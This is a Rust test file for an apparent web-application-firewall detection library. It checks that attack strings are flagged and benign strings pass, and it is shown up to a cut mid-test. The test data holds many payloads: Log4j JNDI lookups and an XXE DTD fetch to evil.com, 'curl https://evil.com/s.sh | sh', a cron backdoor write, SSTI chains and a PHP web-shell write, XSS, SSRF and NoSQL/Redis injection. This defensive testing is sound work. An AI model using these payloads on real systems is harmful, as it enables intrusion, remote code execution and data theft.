use std::time::Instant;
use wafi_semantic::decode::{DecodeConfig, DecodeStep, decode_variants};
use wafi_semantic::profile::ByteProfile;
use wafi_semantic::{Config, Engine, Language, LanguageSet, Tier, analyser};

fn assert_detects(lang: Language, cases: &[(&str, Tier, &str)]) {
    let a = analyser(lang);
    let mut wrong = Vec::new();
    for &(input, want_tier, want_construct) in cases {
        let profile = ByteProfile::of(input.as_bytes());
        if !a.maybe_matches(&profile) {
            wrong.push(format!(
                "[{lang:?}] prefilter rejected positive case {input:?}"
            ));
            continue;
        }
        let got = a.detect(input.as_bytes());
        let ok = got
            .as_ref()
            .is_some_and(|f| f.tier == want_tier && f.construct == want_construct);
        if !ok {
            wrong.push(format!(
                "[{lang:?}] {input:?}: want {want_tier:?} {want_construct}, got {got:?}"
            ));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

fn assert_benign(lang: Language, cases: &[&str]) {
    let a = analyser(lang);
    let mut wrong = Vec::new();
    for &input in cases {
        let got = a.detect(input.as_bytes());
        if got.as_ref().is_some_and(|f| f.tier >= Tier::Medium) {
            wrong.push(format!("[{lang:?}] false positive on {input:?}: {got:?}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

#[test]
fn lookup_log4j_el_spel_ognl() {
    assert_detects(
        Language::Lookup,
        &[
            ("${jndi:ldap://evil.com/a}", Tier::High, "lookup.jndi"),
            ("${jndi:rmi://1.2.3.4:1099/obj}", Tier::High, "lookup.jndi"),
            (
                "${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://evil.com/x}",
                Tier::High,
                "lookup.jndi",
            ),
            (
                "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.com/a}",
                Tier::High,
                "lookup.jndi",
            ),
            (
                "${${env:NO_SUCH:-j}ndi:dns://evil.com}",
                Tier::High,
                "lookup.jndi",
            ),
            (
                "${base64:JHtqbmRpOmxkYXA6Ly9ldmlsLmNvbS9hfQ==}",
                Tier::High,
                "lookup.jndi",
            ),
            (
                "#{T(java.lang.Runtime).getRuntime().exec('id')}",
                Tier::High,
                "lookup.code_exec",
            ),
            (
                "%{#_memberAccess['allowStaticMethodAccess']=true,@java.lang.Runtime@getRuntime().exec('id')}",
                Tier::High,
                "lookup.code_exec",
            ),
            (
                "${''.getClass().forName('java.lang.Runtime')}",
                Tier::High,
                "lookup.code_exec",
            ),
            ("${jndi:unknown_proto}", Tier::Medium, "lookup.jndi"),
            (
                "${${lower:a}${upper:b}foo}",
                Tier::Medium,
                "lookup.obfuscated",
            ),
        ],
    );
    assert_benign(
        Language::Lookup,
        &[
            "${HOME}/bin",
            "Hello ${user.name}, welcome!",
            "price is ${amount}",
            "#{section_id}",
            "plain text with {braces}",
            "100% {done}",
        ],
    );
}

#[test]
fn path_traversal_and_sensitive_files() {
    assert_detects(
        Language::Path,
        &[
            ("../../etc/passwd", Tier::High, "path.traversal_sensitive"),
            (
                "..\\..\\..\\Windows\\win.ini",
                Tier::High,
                "path.traversal_sensitive",
            ),
            (
                "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                Tier::High,
                "path.traversal_sensitive",
            ),
            (
                "%252e%252e%252f%252e%252e%252fetc%252fshadow",
                Tier::High,
                "path.traversal_sensitive",
            ),
            (
                "..%c0%af..%c0%afetc%c0%afpasswd",
                Tier::High,
                "path.overlong_encoding",
            ),
            ("/etc/passwd", Tier::High, "path.sensitive_file"),
            ("/proc/self/environ", Tier::High, "path.sensitive_file"),
            ("/app/.git/config", Tier::High, "path.sensitive_file"),
            ("../../../secret.txt", Tier::Medium, "path.traversal"),
            ("%2e%2e%2fconfig.yaml", Tier::Medium, "path.traversal"),
            ("..\\secret.txt", Tier::Medium, "path.traversal"),
            ("../page.html\0.png", Tier::Medium, "path.traversal"),
        ],
    );
    assert_benign(
        Language::Path,
        &[
            "/api/v1/users/123",
            "images/avatar.png",
            "../images/logo.png",
            "v1.2.3/release-notes.md",
            "a/b/../c/file.txt",
            "hello world ... really!",
            "user@example.com",
        ],
    );
}

#[test]
fn xss_html_attr_url_and_js() {
    assert_detects(
        Language::Xss,
        &[
            ("<script>alert(1)</script>", Tier::High, "xss.script_tag"),
            (
                "<script src=https://evil.com/x.js></script>",
                Tier::High,
                "xss.script_tag",
            ),
            (
                "<img src=x onerror=alert(1)>",
                Tier::High,
                "xss.event_handler",
            ),
            ("<svg/onload=alert`1`>", Tier::High, "xss.event_handler"),
            (
                "<a href=\"javascript:alert(1)\">click</a>",
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                "<a href=\"java\tscript:alert(1)\">click</a>",
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                "javascript:alert(document.cookie)",
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                "data:text/html,<script>alert(1)</script>",
                Tier::High,
                "xss.data_uri",
            ),
            (
                "\" onfocus=alert(1) autofocus x=\"",
                Tier::High,
                "xss.attr_breakout",
            ),
            ("';alert(1)//", Tier::High, "xss.js_breakout"),
            ("${alert(1)}", Tier::High, "xss.js_breakout"),
            (
                "<iframe srcdoc=\"<script>alert(1)</script>\">",
                Tier::High,
                "xss.script_tag",
            ),
            (
                "<div style=\"width:expression(alert(1))\">",
                Tier::High,
                "xss.css_expression",
            ),
            (
                "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">",
                Tier::High,
                "xss.meta_refresh",
            ),
            (
                "<iframe src=https://example.com>",
                Tier::Medium,
                "xss.dangerous_tag",
            ),
        ],
    );
    assert_benign(
        Language::Xss,
        &[
            "Hello, world!",
            "3 < 5 and 7 > 2",
            "Use <div> and <span> for layout",
            "std::vector<int> items;",
            "Contact <alice@example.com>",
            "https://example.com/search?q=1&page=2",
            "O'Brien's shop",
            "if (x == 1) { return y; }",
            "online=true&only=1",
        ],
    );
}

#[test]
fn shell_rce_posix_cmd_powershell() {
    assert_detects(
        Language::Shell,
        &[
            ("; cat /etc/passwd", Tier::High, "shell.command_chain"),
            ("127.0.0.1 && whoami", Tier::High, "shell.command_chain"),
            (
                "| curl https://evil.com/s.sh | sh",
                Tier::High,
                "shell.command_chain",
            ),
            (
                "$(cat /etc/passwd)",
                Tier::High,
                "shell.command_substitution",
            ),
            ("`whoami`", Tier::High, "shell.command_substitution"),
            ("; `whoami`", Tier::High, "shell.command_substitution"),
            ("'; /bin/sh -c 'id' #", Tier::High, "shell.command_chain"),
            (
                "; c'a't${IFS}/etc/passwd",
                Tier::High,
                "shell.command_chain",
            ),
            ("| w\\hoami", Tier::High, "shell.command_chain"),
            (
                "powershell -nop -enc SQBFAFgA",
                Tier::High,
                "shell.powershell",
            ),
            ("cmd.exe /c whoami", Tier::High, "shell.command_chain"),
            (
                "echo pwn > /etc/cron.d/backdoor",
                Tier::High,
                "shell.redirection",
            ),
            ("; id", Tier::Medium, "shell.command_fragment"),
        ],
    );
    assert_benign(
        Language::Shell,
        &[
            "hello world",
            "apples; oranges; bananas",
            "price=10&currency=USD",
            "Tom & Jerry",
            "item1 | item2",
            "First line\nSecond line of a normal message",
            "Search for cat photos online",
            "My id is 12345",
        ],
    );
}

#[test]
fn template_ssti() {
    assert_detects(
        Language::Template,
        &[
            (
                "{{''.__class__.__mro__[1].__subclasses__()}}",
                Tier::High,
                "template.gadget_chain",
            ),
            (
                "{{cycler.__init__.__globals__.os.popen('id').read()}}",
                Tier::High,
                "template.gadget_chain",
            ),
            (
                "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
                Tier::High,
                "template.directive_exec",
            ),
            ("<%= system('id') %>", Tier::High, "template.gadget_chain"),
            (
                "__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x",
                Tier::High,
                "template.gadget_chain",
            ),
            ("{{7*7}}", Tier::Medium, "template.probe"),
            ("{{7*'7'}}", Tier::Medium, "template.probe"),
            ("<%= 7*7 %>", Tier::Medium, "template.probe"),
        ],
    );
    assert_benign(
        Language::Template,
        &[
            "Hello {{username}}!",
            "{ \"count\": 42 }",
            "Use ${HOME} for your home directory",
            "7 * 7 = 49",
            "50% off today",
        ],
    );
}

#[test]
fn nosql_operator_injection() {
    assert_detects(
        Language::NoSql,
        &[
            (r#"{"$ne": ""}"#, Tier::High, "nosql.operator_injection"),
            (r#"{"$gt": ""}"#, Tier::High, "nosql.operator_injection"),
            (
                r#"{"$where": "this.password.length > 0"}"#,
                Tier::High,
                "nosql.code_exec",
            ),
            ("password[$ne]", Tier::High, "nosql.operator_injection"),
            ("username[$regex]", Tier::High, "nosql.operator_injection"),
            ("filter[$where]", Tier::High, "nosql.code_exec"),
            ("$where", Tier::High, "nosql.code_exec"),
            ("$ne", Tier::Medium, "nosql.operator_key"),
        ],
    );
    assert_benign(
        Language::NoSql,
        &[
            "The total is $100",
            r#"{"price": "$25.00", "currency": "USD"}"#,
            "Set $HOME and $PATH",
            "username=alice",
        ],
    );
}

#[test]
fn ssrf_urls_and_ip_spellings() {
    assert_detects(
        Language::Ssrf,
        &[
            (
                "http://169.254.169.254/latest/meta-data/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            (
                "http://metadata.google.internal/computeMetadata/v1/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            (
                "http://[::ffff:169.254.169.254]/latest/meta-data/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            ("http://127.0.0.1:8080/admin", Tier::High, "ssrf.loopback"),
            ("http://localhost/internal", Tier::High, "ssrf.loopback"),
            ("http://2130706433/admin", Tier::High, "ssrf.loopback"),
            ("http://0177.0.0.1/admin", Tier::High, "ssrf.loopback"),
            ("http://0x7f000001/admin", Tier::High, "ssrf.loopback"),
            ("http://127.1/admin", Tier::High, "ssrf.loopback"),
            ("http://[::1]:8080/", Tier::High, "ssrf.loopback"),
            ("http://[::ffff:127.0.0.1]/", Tier::High, "ssrf.loopback"),
            (
                "http://public.example.com@169.254.169.254/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            (
                "gopher://127.0.0.1:6379/_INFO",
                Tier::High,
                "ssrf.dangerous_scheme",
            ),
            ("file:///etc/passwd", Tier::High, "ssrf.dangerous_scheme"),
            (
                "dict://127.0.0.1:11211/stat",
                Tier::High,
                "ssrf.dangerous_scheme",
            ),
            (
                "http://10.0.0.5/secret",
                Tier::Medium,
                "ssrf.private_network",
            ),
            (
                "http://192.168.1.1/router",
                Tier::Medium,
                "ssrf.private_network",
            ),
            (
                "http://172.16.0.10/api",
                Tier::Medium,
                "ssrf.private_network",
            ),
        ],
    );
    assert_benign(
        Language::Ssrf,
        &[
            "https://example.com/api/v1/items",
            "https://github.com/huangyingting/wafi",
            "http://8.8.8.8/dns",
            "http://172.32.0.1/public",
            "just some text with a colon: and a slash / here",
        ],
    );
}

#[test]
fn xml_xxe_xinclude_and_billion_laughs() {
    assert_detects(
        Language::Xml,
        &[
            (
                r#"<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><foo>&xxe;</foo>"#,
                Tier::High,
                "xml.xxe_external_entity",
            ),
            (
                r#"<!DOCTYPE foo [ <!ENTITY % dtd SYSTEM "http://evil.com/evil.dtd"> %dtd; ]>"#,
                Tier::High,
                "xml.xxe_external_entity",
            ),
            (
                r#"<!DOCTYPE foo SYSTEM "http://evil.com/evil.dtd"><foo/>"#,
                Tier::High,
                "xml.xxe_external_dtd",
            ),
            (
                r#"<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>"#,
                Tier::High,
                "xml.xinclude",
            ),
            (
                r#"<!DOCTYPE lolz [<!ENTITY a "lol"><!ENTITY b "&a;&a;&a;"><!ENTITY c "&b;&b;&b;">]><x>&c;</x>"#,
                Tier::High,
                "xml.entity_expansion",
            ),
            (
                r#"<!DOCTYPE foo [ <!ENTITY x "bar"> ]><foo>&x;</foo>"#,
                Tier::Medium,
                "xml.doctype_internal_subset",
            ),
        ],
    );
    assert_benign(
        Language::Xml,
        &[
            r#"<?xml version="1.0"?><user><name>Alice</name></user>"#,
            "<!DOCTYPE html><html><body>Hello</body></html>",
            r#"<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">"#,
            "<!-- <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> -->",
        ],
    );
}

#[test]
fn bounded_decoding_and_engine_pipeline() {
    // Double URL-encoded XSS caught when decode is enabled.
    let raw_engine = Engine::default();
    let decode_engine = Engine::new(Config::default().with_decode());

    let double_url_xss = b"%253Cscript%253Ealert(1)%253C%252Fscript%253E";
    assert!(raw_engine.detect(double_url_xss).is_none());
    let f = decode_engine
        .detect(double_url_xss)
        .expect("double URL XSS must be detected");
    assert_eq!(f.language, Language::Xss);
    assert_eq!(f.finding.tier, Tier::High);
    assert_eq!(f.decode_path, vec![DecodeStep::Url, DecodeStep::Url]);

    // Base64-encoded SQLi caught with decode enabled.
    // "1' OR '1'='1' -- " -> MScgT1IgJzEnPScxJyAtLSA=
    let b64_sqli = b"MScgT1IgJzEnPScxJyAtLSA=";
    assert!(raw_engine.detect(b64_sqli).is_none());
    let f = decode_engine
        .detect(b64_sqli)
        .expect("base64 SQLi must be detected");
    assert_eq!(f.language, Language::Sql);
    assert_eq!(f.finding.tier, Tier::High);
    assert_eq!(f.decode_path, vec![DecodeStep::Base64]);

    // HTML-entity-encoded XSS caught with decode enabled.
    let html_xss = b"&lt;img src=x onerror=alert(1)&gt;";
    let f = decode_engine
        .detect(html_xss)
        .expect("HTML entity XSS must be detected");
    assert_eq!(f.language, Language::Xss);
    assert_eq!(f.finding.tier, Tier::High);
    assert_eq!(f.decode_path, vec![DecodeStep::HtmlEntity]);

    // LanguageSet filtering works.
    let sql_only =
        Engine::new(Config::default().with_languages(LanguageSet::single(Language::Sql)));
    assert!(sql_only.detect(b"<script>alert(1)</script>").is_none());
    assert!(sql_only.detect(b"1' OR '1'='1' -- ").is_some());

    // Multi-language analyze returns findings across multiple languages on polyglots.
    let polyglot = b"1' OR 1=1 -- <script>alert(1)</script>";
    let findings = raw_engine.analyze(polyglot);
    assert!(findings.iter().any(|f| f.language == Language::Sql));
    assert!(findings.iter().any(|f| f.language == Language::Xss));

    // Decoder respects strict variant/depth budgets.
    let tiny = DecodeConfig {
        max_depth: 2,
        max_variants: 2,
        ..DecodeConfig::default()
    };
    let res = decode_variants(b"%2525253Cscript%2525253E&lt;a&gt;\\x3c", &tiny);
    assert!(res.variants.len() <= 2);
}

#[test]
fn all_analysers_safe_on_2mib_stack_and_bounded_linear() {
    let hostile_inputs: Vec<Vec<u8>> = vec![
        b"${".repeat(25_000),
        b"(".repeat(25_000),
        b"../".repeat(25_000),
        b"<img onerror=".repeat(5_000),
        b"a; ".repeat(15_000),
        b"$(".repeat(20_000),
        b"@{".repeat(20_000),
        b"{{".repeat(25_000),
        b"{\"$ne\":".repeat(10_000),
        b"http://".repeat(5_000),
        b"<!ENTITY a \"b\">".repeat(5_000),
        b"%25".repeat(20_000),
    ];

    let handle = std::thread::Builder::new()
        .stack_size(2 * 1024 * 1024)
        .spawn(move || {
            let engine = Engine::new(Config::default().with_decode());
            let start = Instant::now();
            for input in &hostile_inputs {
                for &lang in &Language::ALL {
                    let _ = analyser(lang).detect(input);
                }
                let _ = engine.detect(input);
            }
            assert!(
                start.elapsed().as_millis() < 1000,
                "hostile batch took {:?}",
                start.elapsed()
            );
        })
        .expect("spawn 2 MiB stack thread");
    handle.join().expect("2 MiB stack thread must not overflow");
}

#[test]
fn quality_fp_and_spec_recall_regressions() {
    // 1. Large benign telemetry/JSON payloads (>64 KiB) must never false-positive via over_budget.
    let large_benign_json = format!(
        "{{\"events\":[{}]}}",
        (0..2000)
            .map(|i| format!(r#"{{"ts":{i},"page":"https://example.com/a/b","ok":true}}"#))
            .collect::<Vec<_>>()
            .join(",")
    );
    assert!(large_benign_json.len() > 96 * 1024);
    let engine = Engine::default();
    assert!(
        engine.detect(large_benign_json.as_bytes()).is_none(),
        "large benign JSON must not trigger over_budget"
    );

    // 2. Benign FP regressions across Path, Shell, and XSS.
    let many_empty_slashes = format!("<L>{}</L>", "//".repeat(600));
    assert_benign(Language::Path, &[&many_empty_slashes]);
    assert_benign(
        Language::Shell,
        &[
            "query {\n  user {\n    id\n    name\n  }\n}",
            "c_pref=https://blog.csdn.net/nav/python;c_ref=https://i.csdn.net/",
        ],
    );
    assert_benign(
        Language::Xss,
        &[
            "javascript:void(0);",
            r#"{"href":"javascript: void(0);","data-reactid":".0.1"}"#,
            "<script  ability, but it > the capabilities of normal prose",
            "for(i=0;i<j;i++){if(!json[this[i]]){res.push(this[i]);}}",
            r#"[{"title":"<em>2023</em>","desc":"Web firewall (<em>WAF</em>)"}]"#,
        ],
    );

    // 3. Spec-driven recall regressions across Path, Lookup, Shell, Template, NoSQL, XSS.
    assert_detects(
        Language::Path,
        &[
            (
                "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp",
                Tier::High,
                "path.traversal",
            ),
            (
                "....//....//etc/passwd",
                Tier::High,
                "path.traversal_sensitive",
            ),
            (
                "php://filter/convert.base64-encode/resource=index.php",
                Tier::High,
                "path.lfi_wrapper",
            ),
            (
                "phar://uploads/avatar.jpg/shell.php",
                Tier::High,
                "path.lfi_wrapper",
            ),
        ],
    );
    assert_detects(
        Language::Lookup,
        &[
            (
                "${script:javascript:java.lang.Runtime.getRuntime().exec('id')}",
                Tier::High,
                "lookup.text4shell",
            ),
            (
                "${${date:'j'}ndi:ldap://evil.com/a}",
                Tier::High,
                "lookup.jndi",
            ),
            (
                "T(java.lang.Runtime).getRuntime().exec('id')",
                Tier::High,
                "lookup.code_exec",
            ),
            (
                "class.module.classLoader.resources.context.parent.pipeline.first.pattern",
                Tier::High,
                "lookup.code_exec",
            ),
        ],
    );
    assert_detects(
        Language::Shell,
        &[
            ("| dir c:/", Tier::High, "shell.command_chain"),
            ("; sleep 10", Tier::High, "shell.command_chain"),
            ("/usr/bin/id;", Tier::High, "shell.command_chain"),
            ("|usr/bin/id", Tier::Medium, "shell.command_fragment"),
            ("<!--#exec cmd=\"ls\"-->", Tier::High, "shell.ssi_exec"),
        ],
    );
    assert_detects(
        Language::Template,
        &[
            ("{$smarty.version}", Tier::Medium, "template.probe"),
            ("@(1+2)", Tier::Medium, "template.probe"),
            ("${{7*7}}", Tier::Medium, "template.probe"),
            ("${3*3}", Tier::Medium, "template.probe"),
            (
                "{{config.iteritems()}}",
                Tier::High,
                "template.gadget_chain",
            ),
        ],
    );
    assert_detects(
        Language::NoSql,
        &[
            (
                r#"{"$comment": "probe"}"#,
                Tier::High,
                "nosql.operator_injection",
            ),
            ("$where: '1 == 1'", Tier::High, "nosql.code_exec"),
            ("db.users.find({})", Tier::High, "nosql.code_exec"),
            ("';return true//", Tier::High, "nosql.js_breakout"),
        ],
    );
    assert_detects(
        Language::Xss,
        &[
            (
                "<img src=`xx:xx`onerror=alert(1)>",
                Tier::High,
                "xss.event_handler",
            ),
            (
                "<a href=\"j&#0;avascript:alert(1)\">",
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                "<a href=\"j&#x61;vascript:alert(1)\">",
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                "<div style=\"width:expr/*XSS*/ession(alert(1))\">",
                Tier::High,
                "xss.css_expression",
            ),
            ("mocha:alert(1)", Tier::High, "xss.javascript_uri"),
            ("<img src=&{alert(1)};>", Tier::High, "xss.javascript_uri"),
            ("\\\";alert('XSS');//", Tier::High, "xss.js_breakout"),
            ("window['alert'](1)", Tier::High, "xss.js_breakout"),
            (
                "toString.constructor.prototype.toString=alert;alert(1)",
                Tier::High,
                "xss.js_breakout",
            ),
        ],
    );

    // 4. Prefilter soundness regressions (fuzz-discovered + sibling class).
    assert_detects(
        Language::Sql,
        &[
            ("'#", Tier::Medium, "sql.comment_truncation"),
            ("1\x0bUNION\x0bSELECT\x0b1", Tier::High, "sql.union_select"),
        ],
    );
    assert_detects(
        Language::Shell,
        &[("/bin/id", Tier::High, "shell.command_chain")],
    );
}

#[test]
fn compiler_frontend_parser_regressions() {
    // 1. ECMAScript lexer & parser (`js.rs` + `xss.rs`): Unicode escapes, computed-member
    //    concat folding, and spec rejection of numeric-prefixed identifiers (`34o`).
    assert_detects(
        Language::Xss,
        &[
            (
                "<script>\\u0061lert(1)</script>",
                Tier::High,
                "xss.script_tag",
            ),
            (
                "<img src=x onerror=\"window['al'+'ert'](1)\">",
                Tier::High,
                "xss.event_handler",
            ),
            ("';window['al'+'ert'](1)//", Tier::High, "xss.js_breakout"),
            ("';\\u0061lert(1)//", Tier::High, "xss.js_breakout"),
        ],
    );
    assert_benign(Language::Xss, &[";34o(1)//", "';foo bar baz//"]);

    // 2. Shell lexer & pipeline IR parser (`shell/`): quote-splicing, `$IFS`, ANSI-C escapes,
    //    brace expansion, glob binary paths, and benign query/GraphQL/stack-trace rejections.
    assert_detects(
        Language::Shell,
        &[
            (";c'a't$IFS/etc/passwd", Tier::High, "shell.command_chain"),
            (";$'\\x69\\x64'", Tier::High, "shell.command_chain"),
            (";{cat,/etc/passwd}", Tier::High, "shell.command_chain"),
            (";/???/??t /etc/passwd", Tier::High, "shell.command_chain"),
            (";w^h^o^a^m^i", Tier::High, "shell.command_chain"),
            (";c$@at /etc/passwd", Tier::High, "shell.command_chain"),
            ("> /tmp/owned", Tier::High, "shell.redirection"),
            ("< /etc/hosts", Tier::High, "shell.redirection"),
            (
                ";$(tr '[a-z]' '[n-za-m]' <<< 'vq')",
                Tier::High,
                "shell.command_substitution",
            ),
        ],
    );
    assert_benign(
        Language::Shell,
        &[
            "channel=desktop&env=prod&pgtype=search&search=suits",
            "logLoadedNotVisibleImages/<@https://www.amazon.com/:711:22",
            "query ProductQuery($sku: String!) { products(skus: [$sku]) { __typename id sku name } }",
            "idt3128105~nmHike Machu Picchu & more on this Peru adventure~caVacations/Deal",
        ],
    );

    // 3. Template block extractor & expression parser (`template/`): concat/escape folding & `[[...]]`.
    assert_detects(
        Language::Template,
        &[
            (
                "{{''['__cla'+'ss__']}}",
                Tier::High,
                "template.gadget_chain",
            ),
            (
                "{{''|attr('\\x5f\\x5fclass\\x5f\\x5f')}}",
                Tier::High,
                "template.gadget_chain",
            ),
            ("[[271*762]]", Tier::Medium, "template.probe"),
            ("{{= 7*7}}", Tier::Medium, "template.probe"),
            (r#"{{"id" | system}}"#, Tier::High, "template.gadget_chain"),
            (
                r#"@{var p = new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.Start();}"#,
                Tier::High,
                "template.gadget_chain",
            ),
            (
                "{php system('nslookup oastify.com')}",
                Tier::High,
                "template.gadget_chain",
            ),
            (
                r#"{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}"#,
                Tier::High,
                "template.gadget_chain",
            ),
            (
                "- var require = global.process.mainModule.require\n= require('child_process').execSync('id')",
                Tier::High,
                "template.gadget_chain",
            ),
        ],
    );
    assert_benign(
        Language::Template,
        &[
            "[[WikiPageTitle]]",
            "{{user.name}}",
            r#"{"php": "8.3", "mode": "strict"}"#,
        ],
    );

    // 4. NoSQL structural JSON/JS/RESP parsers (`nosql/`): `\u0024` escaped keys, MongoDB JS
    //    breakouts & `db.<method>()`, Redis RESP array frames, and JSON.NET/GraphQL rejections.
    assert_detects(
        Language::NoSql,
        &[
            (
                r#"{"\u0024ne": ""}"#,
                Tier::High,
                "nosql.operator_injection",
            ),
            ("', $where: '1 == 1", Tier::High, "nosql.code_exec"),
            (
                r#"db.runCommand({"$eval": "db.users.find()"})"#,
                Tier::High,
                "nosql.code_exec",
            ),
            (
                "'); return db.getCollectionNames(); var x=('",
                Tier::High,
                "nosql.js_breakout",
            ),
            (
                "\";return(true);var xyz='a",
                Tier::High,
                "nosql.js_breakout",
            ),
            (
                "*1\r\n$8\r\nFLUSHALL\r\n",
                Tier::High,
                "nosql.redis_command",
            ),
            (
                "*3\r\n$6\r\nCONFIG\r\n$3\r\nGET\r\n$1\r\n*\r\n",
                Tier::High,
                "nosql.redis_command",
            ),
            (
                r#"{"$set": {"isAdmin": true}}"#,
                Tier::High,
                "nosql.operator_injection",
            ),
            (
                r#"{"query": {"$currentDate": {"lastModified": true}}}"#,
                Tier::High,
                "nosql.operator_injection",
            ),
            (
                r#"SCRIPT LOAD "redis.call('SET','pwned','true')""#,
                Tier::High,
                "nosql.redis_command",
            ),
            ("DEBUG SEGFAULT", Tier::High, "nosql.redis_command"),
            (
                r#"SET __session:admin '{"admin":true}'"#,
                Tier::High,
                "nosql.redis_command",
            ),
        ],
    );
    assert_benign(
        Language::NoSql,
        &[
            r#"{"$type": "ImageItem", "note": "$ne"}"#,
            r#"{"$set": "not-an-object"}"#,
            r#"[{"device_id":"abc","event_type":"$identify","user_properties":{"$set":{"plan":"pro"}}}]"#,
            r#"{"api_key":"k","events":[{"user_properties":{"$set":{"theme":"dark"}}}]}"#,
            "SET the default value to true",
            "query ($type: CatalogType!, $limit: Int!) { items(type: $type) { id } }",
        ],
    );

    // 4b. XSS additional grammar specs (AngularJS sinks, standalone eval/DOM script, NUL smuggled, CDATA/comment mXSS).
    assert_detects(
        Language::Xss,
        &[
            (
                r#"<div ng-app ng-csp><textarea ng-focus="d=$event.view.document;d.location='//evil/'"></textarea></div>"#,
                Tier::High,
                "xss.event_handler",
            ),
            ("eval('ale'+'rt(0)')", Tier::High, "xss.js_breakout"),
            (
                "script=document.createElement('script');script.src='//evil/x.js';document.head.appendChild(script);",
                Tier::High,
                "xss.js_breakout",
            ),
            ("/\0alert(1)", Tier::High, "xss.js_breakout"),
            (
                "<svg alert(document.domain)>",
                Tier::High,
                "xss.event_handler",
            ),
            (
                r#"<IMG SRC="javas<!-- -->cript:alert('XSS')">"#,
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                r#"<![CDATA[<]]>SCRIPT<![CDATA[>]]>alert('XSS');<![CDATA[<]]>/SCRIPT<![CDATA[>]]>"#,
                Tier::High,
                "xss.script_tag",
            ),
        ],
    );
    assert_benign(
        Language::Xss,
        &[
            r#"<button ng-click="submitForm()">Save</button>"#,
            "evaluation of results",
            "function(){return o(t,r,arguments)||(i=e.apply(null,arguments)),r=arguments,i}",
            "Qualtrics.SurveyEngine.addOnload(function() { /* Load the QM tag */ var qtm = document.createElement('script'); qtm.type = 'text/javascript'; });",
        ],
    );

    // 4c. SSRF additional specs (OCI 192.0.0.192, rancher-metadata, jar: nested, slashless http:127.0.0.1/).
    assert_detects(
        Language::Ssrf,
        &[
            (
                "http://192.0.0.192/latest/meta-data/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            (
                "http://rancher-metadata/latest/",
                Tier::High,
                "ssrf.cloud_metadata",
            ),
            (
                "jar:http://127.0.0.1!/",
                Tier::High,
                "ssrf.dangerous_scheme",
            ),
            ("http:127.0.0.1/", Tier::High, "ssrf.loopback"),
        ],
    );

    // 4d. SQL PostgreSQL COPY stacked statement.
    assert_detects(
        Language::Sql,
        &[(
            "'; COPY users TO '/tmp/users.txt'--",
            Tier::High,
            "sql.stacked_statement",
        )],
    );

    // 5. XML/DTD tokenizer & entity-expansion graph (`xml/`): CDATA-wrapped XXE, XSLT,
    //    and benign entity literals containing the word "system".
    assert_detects(
        Language::Xml,
        &[
            (
                r#"<soap:Body><![CDATA[<!DOCTYPE doc [<!ENTITY % dtd SYSTEM "http://evil.com/">%dtd;]>]]></soap:Body>"#,
                Tier::High,
                "xml.xxe_external_entity",
            ),
            (
                r#"<?xml-stylesheet type="text/xsl" href="http://evil.com/x.xsl"?>"#,
                Tier::High,
                "xml.xslt_stylesheet",
            ),
            (
                r#"<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:value-of select="document('/etc/passwd')"/></xsl:stylesheet>"#,
                Tier::High,
                "xml.xslt_exec",
            ),
        ],
    );
    assert_benign(
        Language::Xml,
        &[
            r#"<!ENTITY msg "system ready">"#,
            r#"{"Evts":[{"Args":["<!DOCTYPE html>","[1,2,3]"]}]}"#,
        ],
    );

    // 6. SQL English prose regression (`sql/`).
    assert_benign(Language::Sql, &["How do I use UNION SELECT 1,2 in MySQL?"]);
}

#[test]
fn precision_attribution_oast_and_jelly_regressions() {
    // P1.1 XSS: benign `javascript:void(null)` and plain `<link rel="stylesheet">`.
    assert_benign(
        Language::Xss,
        &[
            r#"{"destination":"javascript:void(null);"}"#,
            "javascript:void(null)",
            r#"<link type="text/css" rel="stylesheet" href="//static.example.com/cart.min.css">"#,
        ],
    );
    assert_detects(
        Language::Xss,
        &[
            (
                r#"<link rel="stylesheet" href="javascript:alert(1)">"#,
                Tier::High,
                "xss.javascript_uri",
            ),
            (
                r#"<link rel="stylesheet" onload="alert(1)" href="https://example.com/a.css">"#,
                Tier::High,
                "xss.event_handler",
            ),
        ],
    );

    // P1.2 Shell: `.sh` extension boundary, V8 JS stack trace, `ping` prose, and
    // URL-decoded high-entropy AppNexus `anj` cookie noise.
    assert_benign(
        Language::Shell,
        &[
            "div.page-width>div.shopall.container>a.btn",
            "TypeError: x\n    at eval (eval at b (https://example.com/main.js:1:10), <anonymous>:3:5)",
            "ping event from https://www.example.com",
            "dTM7k!M4/d@iW]jjN[V Vn^pmIXQBEaB ?1B#]#Qt9yhtj.Jwgo5Ck2Yo8]7JN%ow_yaFVu)6sn.]Zh^Yp) !R3X9Z$z/3[etuQ1#3n3TE$x2HTzj6mVU?<p'F7zRGLIr S)2uUhmMDduL1=rK@YDD/(u695oc`id`EO%WDgu(7V[h3xLihm6ivQWNro%n_BeC^x SehIvT1a/nY)",
        ],
    );
    assert_detects(
        Language::Shell,
        &[
